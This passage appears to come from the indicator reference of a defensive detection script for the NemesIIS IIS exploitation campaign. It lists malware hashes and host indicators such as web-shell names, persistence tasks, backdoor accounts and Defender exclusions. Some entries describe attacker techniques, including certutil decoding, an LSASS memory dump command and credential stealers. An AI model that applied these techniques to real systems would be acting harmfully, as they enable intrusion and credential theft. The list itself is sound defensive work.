| 79b3b8b1760bb33a4040d6c4c7d23937492cc8805c0ed0d65bd0e942ebfe633d | `FileEncryptor20.dll`, the decrypted encryptor (it runs in memory, so a file is rare) | H, SE |
| c172cb49d6d903249d222772f912abe5b8f0334d402eb0a7f8011ad4c949a7fe | `README.md`, the Sorry ransom note | U42 |
| 3203fba3bb9aae8e212b10dd67e6b03f1643ca4b27e6d4d16218a8f741ae0f3a | `w<8 hex>.aspx`, the command web shell decoded from `s.b64` | FE |
| 475c79bf20db3c9e6d3b6c2ccbce8720b304ef02a6a590012e1b5dc475a1b9db | `p214e94.ps1`, PowerShell loader | SY |
| 6cf67cc4f8db8c5d03f74398a2f07d7f83d281b6efe316a3e25459540cda32f5 | `c2py_watch_4c8e5c05.ps1`, c2py implant script | SY |
| ec17d94799abc46b219f2cbcc46652857d2c5fb95b1434992398752385afdd37 | `run_support.ps1`, c2py implant script | SY |
| 1d40ff787d0c23b70fd2f2c16c1d863b0579a549ef3a02661d1022db64a6155c | `b.ps1`, the `x.ps1` stager saved as `b.dat` and renamed | SY |
| eae2c9fb5158fcf58135f32912c6d53cae8ddf8c7022593463630b21a9f82cfe | A file Symantec calls suspicious, role not given (Moderate) | SY |
| 23b12f9cd7a3250d26bd329e4e3691028abf51f9061d9e6e9fc2cda1c7f73432 | A file Symantec calls suspicious, role not given (Moderate) | SY |
| dffb8d9dabf39a4c7acde03b7874cd697293aaa0526be7363fe3c68e1e72b764 | A file Symantec calls suspicious, role not given (Moderate) | SY |
| e899643cefefa49c8f330231789a5372e4a0df767f4d080d00b6fdbe2df5a85f | PrintSpoofer build of the Russian-speaking operator | SR |
| 00f186ee65275a66cd079f4e887f557bedee2898cc7efc5840c62f7bd077557c | CoercedPotato build of the Russian-speaking operator | SR |
| 473d5386e2b6e22a2d718460dbcb33ae2b58e59864a7d2bec672be3d1f2fd2cf | `nc.ps1` cloud-credential stealer served by the relay | LV, HF |
| 7c62121218dd9b40e1ff00c91ec606d04d2ac5a0e54d8b8d2480afd7027fc1a7 | `gp2.exe`, a potato build of the pentest crew | LV |
| 8048bfb0dfc79292a5c5ab2176e1058de4edc64c8f1950611e3b03c008a0b405 | `ps2.exe`, a potato build of the pentest crew | LV |
| 6834da55663dc125add9749f8e25320dd639b4e4d4a21d92b5e0b7bf641036d3 | `ps3.exe`, a potato build of the pentest crew | LV |
| c84734bffd52a216f5f057b8d860f215d834e2bedd57385e127f30015cf0e1f2 | `ps_small.exe`, a potato build of the pentest crew | LV |
| 32ccaf612205bcedef83c7c8ebe42d81a8b0bac1575cc7e415ee3fad2871eafe | `psc64.exe`, a potato build of the pentest crew | LV |
| 439fe9fdd4348a0ad70a3c796e4628d64650cac33abe83395d28f1dd7b230113 | `psx.exe`, a potato build of the pentest crew | LV |
| f95c4e3b5ad0582200e50de8e26dff96b73ee7cd05f81a3c356a8c98e850b6c6 | `psx.exe`, a potato build of the pentest crew (second version) | LV |
| 1c79f157538f790db2de6b58aa8dbc0152320bcb344a510bf94b8b2cb80f6f69 | `psx2.exe`, a potato build of the pentest crew | LV |
| fd3e82c1f636ce852fef21534957cb618dc28184383268cc8e233639e1b42263 | `sp64.exe`, a potato build of the pentest crew | LV |
| aec01f4ca72e85a9d78c2e0ad5ef37f0a6f201d9c9dcef265971a890cd41653b | `spx.exe`, a potato build of the pentest crew | LV |
| ddb79c165a61345d31f83f60bbd0cc427fc07fdd3f97c1f8276aeb8cacec154c | `spx2.exe`, a potato build of the pentest crew | LV |
| c48cf8d63448ec331dcc896fcb20279cc726eb953e2b3bc5b7e4d22f49202793 | `a2.exe`, a build of the pentest crew | LV |
| 8217f4ada53b10e34de0562bdff2f83c3828c93f877700ed98e941a44214f611 | `hello.exe`, a build of the pentest crew | LV |
| ddc99bfaa1b4ab211a6994ed342cd71104caa21a263d1dd2d73fb5f90387e812 | `hi.exe`, a build of the pentest crew | LV |
| 5866f75eeba6aece778c04d0517264515d7cdb9c1add0dc5bfd27db1eb1aba06 | `hx.exe`, a build of the pentest crew | LV |
| c41c842d9797efa7f26197b5c878f4eaad740f32ec482c0822578a3b8f36c112 | `msedge.exe` / `svchost.exe` / `iis2shell.exe`, the Polygon EtherHiding C2 implant | DD, DT |
| ba135902eab767b17147f7b6352febb81ea40b624b1e7d89d82a86cb29a89f25 | `msedge.exe` / `fontdrvhost.exe`, the EtherHiding implant | DD |
| 3942c2478e7505d4bf14cbd6d7950ae80eca21d4e074137fa564f769993391ec | `msedge.exe` / `fontdrvhost.exe`, the EtherHiding implant (another build) | DD |
| 304c528554cbe9dc262dd40cd8d1c8aeaa7fcfc748f456ea5dd86f13e7c91dd1 | `1.exe` / `C:\ProgramData\windows-check-tools.exe`, a custom Go C2 implant | DD |
| b67e9477a0abebe0d9eafdb295c6f085dd8f003f368c138e5529f9e3e728ec6a | `install-1.bat`, MinerMonitor Node.js agent and XMRig installer | DD, DT, RQ |
| 1f9c4147e4f47efd381759bed6b84b9d058936a0e2d07846f3264837cc1d5b0f | `jer1.exe`, WinRAR SFX and NSSM coin-miner installer | DD |
| 66b1bb67e80b9db55f091d56f42c6e4b3c6886e928cb12a9e1f98730756c1c3a | `webshell.asp`, a public ASP command web shell (Moderate) | DD |
| 1f017b6c26ffc10fc4dba80fd1156573d280c58bcb1f618a47a5f5c4b6eee6e2 | Meterpreter DLL talking to 196.251.102[.]210 | DD |
| f55da5a1644f748d0fe6b7ee101a81df3f6c061a6e45d887a31f0a33b3b2cb79 | `sync_status.exe`, in-memory route loader | SR |
| 0b197845e99680fea65f703410a63b44dfee66341ca3ee240127f6d6ce27c2dc | `s5b.dll` / `nso_s5b.dll`, loader with a TCP relay | SR |
| 768c0cdbdeb30c0a261eabee8286fc673a6852d18ac920bc77b0eba2c54e5075 | `s.dll`, loader variant | SR |
| 9bbe13477917de0d3dcc1df205f8b0e02dc718c352535782ab0eff4e4cad5364 | `nso_s2.dll`, loader variant | SR |
| 9448ecdf33ee8eec45a7f9b77419d33fc26bede73a0e91202767f4968584e6dd | `nso_s4.dll`, data-export loader variant | SR |
| 8f5017d7ef7275b104eb17feb92a83b93ca3fb2288541e4489fa8e03211c12e7 | `nso_s5.dll`, data-export loader variant | SR |
| bc732ce1f66a627dc1f8c65e31e5bb032986694938a312171de3a1594af3246c | `cs26.exe`, .NET staging binary | SR |
| e6c868b117119c29beb7d369093f8ee9690efacba12a8f666cdc139ca757ef9c | `gh/x.bin`, .NET payload | SR |
| 4d87be1ef0b2d4e54b5cb54a096c2825f1aac298b149787bb2ca8d8151354a62 | `win_upd.aspx`, a web shell that hides its output in a PNG | HF |
| a653e72320c11f5f1022c54ec9428fa8003fefbd787ed193da19cee741dc8e92 | `install.ps1`, XMRig installer | HF |
| 0fe8837a782e4bd6aa4e54dc1e257cf24de3d1df1aea082f6f8f0a621792190a | `p-19.ps1`, information stealer | HF |
| 7fa20980ca4f347dd9eed3c34fd2d42cca60dc609196634d2f9868349d189fef | `credscan6.ps1`, credential stealer run in memory | HF |
| 52aaa217469abbaa7c3bf1e142bc96b03c54e69a1bc575b5cb80af8e0a3bb9c6 | `nc.ps1`, a version with an `eu.org` relay, found on a file analysis platform (Moderate) | HF |
| d7a626dcd4a3ccfc0ab8ed4823d734731ed0578663b25130f65c50d9af6bdddc | `svchost.exe`, the nmdl downloader | HF |
| 15b6d510237820ef2dc5ceb250f1889d6064c797460f2b84554fa8d62599aaeb | `vmware.exe`, the hcons-agent launcher | HF |
| fdc48c1d1af08eda61ea3a34151c16d6d15772ea56dbea88567f6201454ec2ad | `r.ps1`, the NMS1 ransomware (encrypts to `.nmss`) | DV |
| 9a61586b5abb725285689e01c9b068ac8299510fd6cb3307f2634d89ba8cc08e | `mine.cmd`, the miner bootstrap of the same operator | DV |
| ecd9d40e1e5c688c10058c0ca0a08cf1e6678084813683032d29e869341c2f51 | `Chrome-2.exe` from the alphaprod S3 bucket, a Monero mining worm; NemesIIS attackers saved it as `C:\Windows\Temp\Chrome-2.exe` with the quoted certutil form (HL, RD) | MO |
| ce86b976ff582588a6f1e87b7f12c250b8952bb1954309a252cb1c1f0dc41d3b | Miner, a renamed XMRig build that loads `WinRing0x64.sys` (ransomware case 1) | SO |
| 5305d8d3ee9aa4b136662a890c3d9b723d5fd35355badb4a32adb7411425cea1 | `project.xml`, the MSBuild loader of the `.sorry` ransomware (variant 1) | SO |
| 942643275489f23eca31386cdc522f5dc50fba562ff2d1a04b374b04ccf0dcea | `project.xml`, the MSBuild loader of the `.sorry` ransomware (variant 2) | SO |
| 6b3118e9792775dfac3f7d08a7a073abd19437f4b56fb13da4ba5c4f3f16863f | Listed by Sophos telemetry without a file name (Moderate) | SO |
| 30d8a30a0a9606cf7b4813eed6ed7f7e031b899718f608194a0a90364caeff8f | `Chrome-2.exe` (7,793,746 bytes, UPX-packed, 64-bit) from the alphaprod S3 bucket, saved as `C:\Windows\Temp\Chrome-2.exe`; differs from the MoneroOcean hash for the same path | LV |
| 62521ed82230a0ea3b995bd11719521e5bf17abb70f67a94d01fb638ab79ed45 | `1hu1.exe`, the first-stage Gh0st RAT downloader, dropped in the `w3wp.exe` working directory | WT |
| 581a0c3368a327af66becd559c2741d7ef92e9c52ace9526b8f2bc8867e9cb7d | `Online.dll`, the Gh0st RAT reflective DLL implant | WT |
| 43acb92c5b662f95037a3fa7cfe5fb321c4907364e120b6e13e2ed42c024bd21 | `inst178490.hta`, cryptominer dropper from 2.57.122[.]129:9099 | WT |
| 1db82169abee385db44f332d5307ddc63a2f00dcc7cd6faeedfc9165daa0e93e | Loader, an earlier build | IW |
| 2aaa6cc9984ccb8c67847a985a37d8f76ddb5d77591fe21e94350296bac10519 | Payload carried inside the loaders | IW |
| ff8e50436785427fef9aff7c348a7293cbc820a13714d901e057bd7398b555af | `tdrv2.exe`, a test program of unknown purpose (Moderate) | IW |
| 6b802e0b0f20c74edd7761f99e9f4dab392246ef0e7feaf09744cd5a46c58c32 | `VMware.exe` from 64.204.80[.]111, saved as `v.exe` (given as a VirusTotal link; Moderate) | ISC |
| 02ffab86036c1ba034e8b040f07728a27d2a3e8b554c73f47362a730d8a0cae4 | Cobalt Strike beacon, decoded in memory by its loader | ES |
| 648ac4311e9ccd70ebf9f7ee49b857ea410fd75327be6d9807d8119ca3db33f9 | PowerShell loader of a Cobalt Strike beacon (stage 2) | ES |
| 96661e3d54e85246176c356549cb31dbcc02e6bfa840d8e2607c5d9885676d6d | WolF web shell | ES |
| 4e6ed73b67a01a3ca438d18f13a9f8c129b2a5a8d96064b3a825bb8a1dbcd467 | `ant.aspx`, an AntSword web shell | ES |
| de2282e3aa44d3876c1c242c98428bfb8c6c99d2143712afb2104621a8de1728 | EtherSnake, a Python backdoor that reads its C2 from a smart contract | ES, RQ |
| 02c28d2dc4913434607a15947b93dc7c6185f7009f190bac8fc648e2d681fd41 | `sihosts.exe`, the NemesIIS Autohunt worm (ESET gives its SHA-1) | MSB, BZ, ET, FS |
| cbb8f8a2d15268bd0cea5221e2c11994082ea1d2af7845b4dd58c51728bd6e7b | `nx.aspx`, file name only (Moderate) | LB |
| 209bd3b57a87aa2adcfb17ad2d618c570b4a338c7b1b60176f1bd262425920c5 | `nx.php`, file name only (Moderate) | LB |
| fa47401fc174698bcd621040c9b183f1abea56e17d5f7d992fec6118339aff00 | `FujimiHelper.exe`, file name only (Moderate) | LB |
| 96464d68a41b787d7499302bf37ccaac511f8c144588e299ca782f26025c6f38 | `datacheck.js`, restarted at logon by the `UpdateIntegrity` task (possible Pikabot, not confirmed) | H |
| af80fcd4741a28c7505b0ca378ff8c9eb25dc869031b8b7a45c574271703a063 | `mrmcoreR.dll`, a malicious DLL loaded by a copy of `mcbuilder.exe` (possible Pikabot, not confirmed) | H |
| 3915ffe2f8f9bf922b3c2932bc36567d3502eb3d4ea39c6227ebb178715e5647 | `iis.exe` / `iisadmin.exe.exe`, loader of the Autohunt worm | MSB, BZ |
| 9a58148e4e1c76300bfb963558d0c8a66bee0a7f8a724ec91b6b3b05c0081b83 | Loader of the Autohunt worm | MSB, FS |
| 31ded54b265bfca16fcf092de87066e39c57c492a80ad967b5d4cc21998c7ac3 | The Autohunt worm, a second build | MSB, FS |
| 82467fa1aa78855efa7a82b6592481c5e249bd8aa6fc5a11a85177f0ddbf4836 | PowerShell dropper of a Cobalt Strike beacon | RL |
| 52cd6909d06b3fb07bb8bbde54ec317463051f2c937cc425d7fd12be9ae533c9 | PowerShell dropper of a Cobalt Strike beacon | RL |
| 8c73ad1d52bc67b0fcb4b9a1b1b29ea242ba3fc8efbe3e89230d9e106da33863 | `install-1.bat` from 182.255.88[.]100, saved as `C:\Windows\Temp\i.bat` | GZ |
| 3ad0699cb0dfab2bc009ba51e549c9a842c4cefca570274cc91c8c43198b6b23 | C# ASPX web shell that answers only to a key in a request header | DF |
| 671d8c70f9ecdc6f87dd80a526bff7cc7a0d17ed31f164cf5fe4c52764c1d371 | `SvcTelemetry.exe` of the operator that swept Japanese IIS servers | LV |
| df15eebcccfcbc6898bf59a61e46dd3098db33cd06da2ff234457cbb9ddc59b5 | `SvcTelemetry.dll`, a DLL beacon placed in `C:\Windows\Temp` and loaded through `AppInit_DLLs`; calls back on port 9001 | LV |
| 43bcbcbbda335064a64603f8ac884c0a603da17c0f9af088afbd420758d5b939 | `bd.bat`: one certutil download line of the same operator | LV |
| 187589387605f7975f2c7bd087e9af4d9599c9e8071cb121c2070b17aa9bd753 | `ns2.dll`, NemMod, an ASP.NET backdoor that hooks the IIS request pipeline | AW |
| 02e9e5b9a2a42de6e187bb0729368d0fd11682ca4e56be661137acbc9d7f2fe7 | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| 09b7d4acf3ca2a053f454da4dffbdbf8274702267618d5e5c7e47df431bd57fe | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| 10c7282e532752ef9914d8d6d3ba4b7ad070a1a212914332c0e9c29f71df2392 | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| 251459d5c4bfc6b27ea7c140fe0a5c89a1169043f1ff8cae59bad1ccc03916bd | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| 28d236dab1352e46925c2f4a7fa6898ef7011f8e434807616399417be29a48c9 | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| 5a4deeaaf20897c1afa4404d9790db4ca57a81580db090bb0618c3b3152034a4 | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| 662d062a08f454955ae13557bd74e4dab423104757b03ba206097421e0304349 | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| 7084b5fae414e06cd6f5e04d5793fd84375ae444623d5a3d83ccf2f596905200 | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| 75e2ed10afc31d1e88dae2d276aedbe667b41a9105611225c346c32bc453c3c5 | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| 8640260dadb3e5531dbb57033da69cf2c5af7351bfd758b34bbcdf5ffcba8fe3 | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| 91a28e8c6ebf8ec31e49bb5ce175d81ed1e539dc37b54450f739a551c51b058b | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| 9a7a8e86d7a19914ba8d8694416e01a6a51bbdbb8eaa778897bf1a4a632f226f | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| 9d7e89002b02d1e235183a0c1956894301475f9094e4e9f65fb56b690d5b31b9 | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| a0c7332672bf798d43c396d311b9bfc239871206ed0f42333b0abe3f91be36bf | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| bca583bd862502c4840108c6f5e545a124972ec302e9a082ed25cbaf2cb5b6eb | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| ce1e0d82f14af85fa3a275a0391f77b60ec60aa22ca8cd60b9ab8bb57426ef22 | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| b54101adc58235c3b58330b9be2a54d1be3081586a3e676114142c27282be515 | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| 6182af5049da253038d9fba57d4c5b9094a6d6c05726bfa34f9badc8331787ef | DSHBackdoor, a backdoor family deployed through NemesIIS | TR |
| 6324a862350dda09217a62f19f42fdbcd727d7638c2ddaab42d35b79c74a2be5 | TDGate, Windows build | TR |
| 60db43c2b735e6c9287eb11e2c2127f9873e7868754831e86388af1d76a9ea35 | TDGate, Windows build | TR |
| 68d7093b581fcbc1e833dc523d016d6618c9e53881e1cd8965bf2e56b171410a | `nk_fud_multi4.exe`, NukeRAT from 179.43.183[.]154, saved as `C:\Windows\Temp\nkp6.exe` on an affected server | RL, WS |
| 9a5e5e58f2e4a3e394ba47acdd167a707c179b06ee6b6a103debb8ce5c217fa8 | `nk_fud_a.exe`, a second NukeRAT build from the same host; not seen on a victim (Moderate) | RL |
| 33e2972836180534766168e6971e8ac2ec098b849bba6fa6de45499e6d86bad0 | `FileEncryptor20.dll`, Sorry ransomware Variant A with its C2 143.198.171[.]155, the same in two waves (it runs in memory, so a file is rare) | SE |
| 9320afe66c18375ed34127874ab1ea7cbaf0e4cd845281da5cb40b515ff05533 | `payload.dat`, the Sorry ransomware Variant A package, the same in three `DeviceHealth_<10 hex>` folders | SE |
| 9916f2460dd65e01a3144dfe4287208d77d4abcd4040acdf697b256146a8253d | `bootstrap.ps1`, stage 2 of the Millenium RAT and miner chain (`/v1/bootstrap` on 77.239.124[.]139) | TL |
| 6256c955f4f406ec5bdecdcb5f64c10bbb05981e23f58f3956760d8ca3b92938 | `agent.exe`, Millenium RAT v4.6 (`/v1/agent`) | TL |
| 7c59fac38d9468e0f6fdc8edbc8225fc47d5904b658be62b8c475cd2ce02950b | `report.ps1`, sends the end of the miner log to `/v1/log` (Moderate: a small script that may differ per host) | TL |
| 3a6b60c17904faeb7c0697f55c1f1bba31a098f7d00993109c943ecdff8d00a5 | `watchdog.cmd`, keeps the miner `daemon.exe` running (Moderate: a small script that may differ per host) | TL |
| 8faf7ac5e6e60927a2e5a6e34891bfd57dcb9b09bde1c7f0cfdf1ce09e444d08 | `App.Core.dll`, a managed IIS implant (module `App.Core.RequestModule`), taken from an attacker's server, not from a victim (Moderate) | FS |
| 29dc8ce5c77b2aa1ddccdaa76ee17dd3f0d45e4b1aef789a699850d17e791786 | A native loader related to the Autohunt worm, from an attacker's server (Moderate) | FS |

A hash match is reported as `ConfirmedArtifact` / High confidence (`NEM-HASH-001`): the file is a known malicious
file. It does not show which vulnerability brought it there. One exception: the genuine `zoom.exe` above is Medium
(`PotentialExecutionArtifact`, Low confidence) outside a Temp folder, where it is probably the real program.

360 also lists the MD5 `c130b2232e6b2370bb7cc4ebbb370421`. The script matches SHA-256 only, so it is listed here
and not matched. The same goes for the MD5 and imphash Arctic Wolf gives for `nw2.exe` and its JA3 fingerprints, and for the MD5 and
SHA-1 values Huntress gives for the Sorry files. SOCRadar's `poc_v3.py` and `nemesiis.py` are not listed: they run on
the attacker's machine. Also not listed: public tools (Lupovis: chisel, SharpEfsPotato, SweetPotato, Rubeus, mimikatz,
mimilove, rsocks; Datadog: SweetPotato), Linux files (Datadog), SOCRadar's `vcshell.jsp` and `gost`, HarfangLab's two
compiled exploit pages (the hash differs for every compile) and decoy PNG, and Divert's Notepad++ packages and plugin DLLs. Nor are watchTowr's SHA-256 of `poc_nemesiis_rce.txt` (the `whoami`
output, different on every host) and of six compiled exploit pages and build records (different for every compile).
Also not listed from 2.13.0: the hashes Lupovis gives for the IIS2Bleed operators' own scripts and for public tools
(mimikatz, chisel, an AS-REP roasting tool), the two C# beacon source files of the Japan operator, Threatray's memory
images and the samples it does not link to NemesIIS, and its BootRepair driver (as in 2.8.0: nothing says the driver
itself is malicious).
Also not listed from 2.14.0: the hash Forescout gives for the operator's `sql.exe` wrapper (nothing says it runs on
victims), its decompressed batch resource and raw IL (not files on disk), and the hashes ThreatLocker gives for the
miner `daemon.exe`, its `config.json` and `chrome_decrypt.dll` (public or per-victim files).

## Host: files, tasks, registry

| Indicator | Context | Source |
|---|---|---|
| `n<12 hex>.txt` (`nf54ee217e38e.txt`, `n9d5927284cf2.txt`) in `%TEMP%`, `C:\Windows\Temp` or the app pool's Temp | Write-probe leftovers | 360 |
| `C:\Windows\System32\svchost.<random>.exe` (`svchost.Wbrqd.exe`) | Weaxor ransomware binary with a fake process name (`NEM-RANSOM-001`) | 360 |
| Files ending `.wxx` (360) or `.rox` (SO, CY, TD), and `C:\bootmgr.rox` (SO) | Encrypted by Weaxor; counted in Temp folders and web roots only, and `C:\bootmgr.rox` at the drive root (`NEM-RANSOM-001`). The ransom notes `rox.txt` and `RECOVERY INFORMATION.txt` are not checked: plain names, and Sophos gives no folder | 360, SO |
| Files ending `.sorry` or `.tmpab` | Renamed by ransomware in a second-wave case; counted like `.wxx` (`NEM-RANSOM-001`) | AW |
| New `.vb` / `.dll` in `Temporary ASP.NET Files` | Compiled exploit payload; covered by section 9f and `NEM-ARTEX-002`. The exploit's own structure in `.vb` files and `.compiled` records, also in a site's own compile folder, is `NEM-CACHE-001` (H, EL) | 360 |
| `Switch.System.IO.UseLegacyPathHandling=true` (config, app setting or `HKLM\SOFTWARE\Microsoft\.NETFramework\AppContext`), `<httpRuntime targetFramework>` below 4.6.2 or missing, `urlLinePragmas="true"`, `LinePragmas="true"` in a page directive, a Defender exclusion on `Temporary ASP.NET Files` or a site's compile folder | Settings Microsoft's interim workaround (4c) turns off or removes. Exposure, not an indicator: Medium while the .NET fix is missing, Info after it. A missing `targetFramework` is one Info summary | MSB |
| `httpLogging dontLog="true"`, `logFile enabled="false"`, a handler for image or static files that runs code, an ISAPI filter outside Windows, a managed module that is not `System.*` or `Microsoft.*`, a native module outside Windows and Program Files or not validly signed | IIS request logging switched off, or extra code loaded by IIS (`NEM-IIS-001`). Third-party managed modules are Info unless their file changed in the window | SG, EL, MS22 |
| App pool `processModel` with a `userName` in `applicationHost.config` | The account's password is stored there (encrypted) and `appcmd` can print it: rotate it after a High finding. Info; the password is never read or printed | FE, EL |
| `client_console.exe` in `C:\Windows\Temp` | Program served by the attacking address and started | HL |
| `PotatoRun.exe`, `PotatoRun.exe.b64` in `C:\Windows\TEMP` | Privilege-escalation tool written in 15 base64 pieces and rebuilt with `certutil -decode` (any `*potato*.exe` in a command line counts for `NEM-ARTEX-004`) | HL |
| `nem_probe.txt`, `nn.txt`, `nms<digits>.txt` in Temp | Write probe and command output that is read back later | HL |
| `WebGrease.Ext.dll` in `C:\inetpub\wwwroot\bin` or Temp | HTTP-module backdoor; the real library is called `WebGrease.dll` | HL |
| `svchost.exe` in `C:\Windows\Temp` | The XMRig above (already a listed Temp name) | HL |
| `C:\inetpub\wwwroot\default_jsbg.ashx` | Encrypted web shell; Field Effect saw the write attempted and could not establish that it was created (update 8) | FE |
| `C:\ProgramData\winsvc.exe` | Variant E payload | FE |
| Scheduled tasks `WinComponent`, `WinUpdate`, `WinWatchdog` | Variant E persistence | FE |
| `WinComponent` value in HKLM/HKCU `...\CurrentVersion\Run` | Variant E persistence | FE |
| `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\WinComponent.lnk` | Variant E persistence | FE |
| `zoom.exe` + `WINMM.dll` in a `W<number>` folder under Temp | DLL side-loading: a genuine signed Zoom program loads the attacker's `WINMM.dll`, which loads vulnerable drivers to stop antivirus products. Detect it by the folder, not by the hash | FE, NA |
| `svchost.exe` in Temp, run with `--bypass` / `--nosb` | TDGate / Stratum relay | FE |
| `C:\Windows\Temp\svc.exe`, `p.ps1`, `gp.exe` (GodPotato), `iis2.exe`, `nm-helper.exe` | Payloads | FE |
| `%TEMP%\o`, `%TEMP%\e`, `%TEMP%\s.b64` | Command output / web shell staging | FE |
| `%TEMP%\kh_of<id>`, `%TEMP%\kh_ef<id>` | Command output and errors of a later variant (2026-12-14), closed with `KH-END` | FE |
| `C:\Windows\Temp\o_<4 to 6 chars>.txt`, `KB<digits>.tmp`, `nmx_<8 hex>.txt`, `nem_<8 hex>.txt`, `hdbnljaf*` | Command output (Guardz saw 4 to 6 characters after `o_`) | FE, R7, SO, GZ |
| `C:\inetpub\wwwroot\w<8 hex>.aspx` (parameter `p`) | Web shell | FE |
| `zz_probe.txt` in web roots | Writable-directory probe | FE |
| `C:\Users\Public\AGHelper_x64.exe` | Hands-on tool | FE |
| `C:\ProgramData\netsvc\` (`netsvc.exe`, `config.json`) and a Defender exclusion for it | Second-wave miner | A, H |
| `C:\ProgramData\b.bat`, `C:\ProgramData\pwsh.exe` (a copy of PowerShell), `C:\ProgramData\b\p.ps1`, `C:\Windows\Temp\b.dat` | Loaders and stagers | K, A |
| `C:\ProgramData\.k-<ip>_443\` | Miner folder | A |
| `C:\ProgramData\WinHost\winhost.exe`, `C:\Users\Public\nvm.exe` | Implant and dropper | BD |
| `svchost.<5 random chars>.exe` in `C:\Windows\System32` (the real one is `svchost.exe`) | Ransomware, reported as Medium because the name pattern comes from one vendor | BD |
| `MARKEROK` in a command line | Printed after an egress check against `msftconnecttest.com` | BD |
| `C:\Users\Public\ws.b64`, `C:\Users\Public\pot.ps1` | Web shell staging | K |
| `m15.dll`, `netsrv.exe`, `FinalNimAgent.exe` | Payloads | H, A |
| `_vti_<6 hex>.aspx` in `aspnet_client`, `system_web`, `Config`, `App_Start` | Keyed web shells | H |
| `svc_<6 chars>.aspx`, `health.aspx` in the web root | Web shells | K |
| Scheduled task `MicrosoftEdgeUpdateTask<4 hex>`, `%Startup%\MicrosoftEdgeUpdate.cmd`, `<8 hex>_svc.cmd`, `%TEMP%\EdgeComponentStaging\` | Persistence (Python-based wave) | H |
| Local administrator named `svc_iis*` (hidden), created through GodPotato | Backdoor account | A |
| Local administrator named `nmsadm` (hidden), with RDP and a WinRM listener turned on, all as SYSTEM | Backdoor account (High by name) | U42 |
| Local account named `svc32`, created through PowerShell | Backdoor account (High by name) | BD, WS |
| Local administrator account `WsUsUpd`, created through a batch file; domain account `svcprobe1`, added to Domain Admins | Attacker accounts (Medium: one source each) | S1, LV |
| A member added to Domain Admins, Schema Admins or Enterprise Admins (4728, 4756; by group SID, so in any language) | IIS2Bleed operator A made its account a domain admin (Medium, Low confidence: an administrator can make the same change) | LV |
| Microsoft Defender exclusions you did not add (`Get-MpPreference`) | Attacker folder excluded before download | A |
| `NEMESIIS-RCE:` / `X-NemesIIS` inside generated `.vb` source or `App_Web_*.dll` in `Temporary ASP.NET Files`; also the split marker `NEMESIIS-R` + `CE:`, `SPLOITUS-RCE:` and `_useLegacyPathHandling` (HL) | Public marker PoC compiled by the server | H, HL |
| `@NEM@`, `__nem_` (UB) or `NEMESIISEND9F3A` (SO, Table 1 of its live blog; TN gives `NEMESISEND<4 hex>`, and the script matches both spellings) inside a compiled file in `Temporary ASP.NET Files` | PoC and tool markers from one source each. Medium / Low: not checked against the exploit code | UB, SO, TN |
| `DoNotSanitizeCodeDomPragmaFileName`, `UseLegacySuspiciousPhysicalPathCheck` compatibility overrides | Can disable the fix's protections | TS |
| Run-key value `WinHealthMonitor` (user Run key; N-able gives no data) | RAT persistence (High by name, Moderate confidence) | NA |
| Files `o` and `e` in `%TEMP%` holding the labels `~~D~~` ... `~~END~~` | Output of the AD discovery command (only the labels are reported, never the content) | FE |
| `sh.aspx` in a web root, especially an Office Web Apps web root, with `srv.exe` activity | Web-shell placement attempt (`NEM-ARTEX-003`; the names alone are common) | MSB |
| `x64proc=` and `x64os=` in a new or changed web file, or in a compiled file in `Temporary ASP.NET Files` | Reply of a web shell placed under `/owa/auth` and `/Citrix/StoreWeb`. It also returns `identity=`, `domain=`, `user=`, `machine=`, `ver=`, `clr=` and `proc=w3wp:` (`NEM-SHELL-001`) | HR |
| Scheduled tasks `WinHostUpdate`, `WinHostBoot`; Run value `WinHost` (pointing to `C:\ProgramData\WinHost\winhost.exe`); `C:\ProgramData\WinHost\agent.exe` | WinHost implant persistence | EL |
| Scheduled task `WindowsTask` | Persistence. Medium: other software could use the name | EL |
| Scheduled tasks `ZV7HqjIjz5`, `ZV7HqjIjz5Svc`; Run value `suFvKXWtWck` | Persistence | A |
| Scheduled tasks `npp_<digits>` (at start-up) and `npp_<digits>m` (every 5 minutes), as SYSTEM | Notepad++ backdoor persistence | LV |
| `C:\ProgramData\MSAgent\npp.nzp` (with `pl\npp_*\notepad++.exe`), `C:\tempXLINK\`, `C:\inetpub\temp\lsass.dmp` | Backdoor package, command-output folder, LSASS dump (`pd.exe -accepteula -ma`) | LV |
| `nemesis_part_<NN>.txt`, `nemesis_collect.ps1`, `ps_7194d050.dat` in Temp | Files of the `nms` / `nc.ps1` stealer | A |
| `settings_prod_*.aspx` (EL), `nxw3b.aspx` (CY), `inject_memshell.aspx` (K), `win_upd.aspx` (SO telemetry) in a web root | Web shells. The generic patterns `w<8 hex>.aspx`, `svc_<6>.aspx`, `settings_prod_*.aspx` and `win_upd.aspx` also fit ordinary pages (`svc_status.aspx`): High only when the file also holds command-execution code (`ProcessStartInfo`, `Process.Start`, `FromBase64String`, `Request["p"]`), Medium otherwise. The other names stay High | EL, CY, K, SO |
| Scheduled tasks `WinNetCacheSvc` (every 10 minutes, runs the backdoor with `--bypass`) and `WinNetCacheSvcBoot` (at start-up); Run value `WinNetCacheSvc` under HKCU | TdAgent backdoor persistence, confirmed in a sandbox | AW |
| `nwt.exe` in `%TEMP%`, `C:\Windows\Temp`, `C:\ProgramData` or `C:\Users\Public`; `tdup_trace.log` and `.X<6 hex>-u` (`.X19841f-u`, `.X83d322-u`) in Temp | The TdAgent backdoor (`nw2.exe` saved as `nwt.exe`), its trace log and marker files | AW |
| `resp1a2b3.aspx`, `nms_k7p.aspx` in a web root (exact names) | ASPX files exploit payloads tried to write | AW |
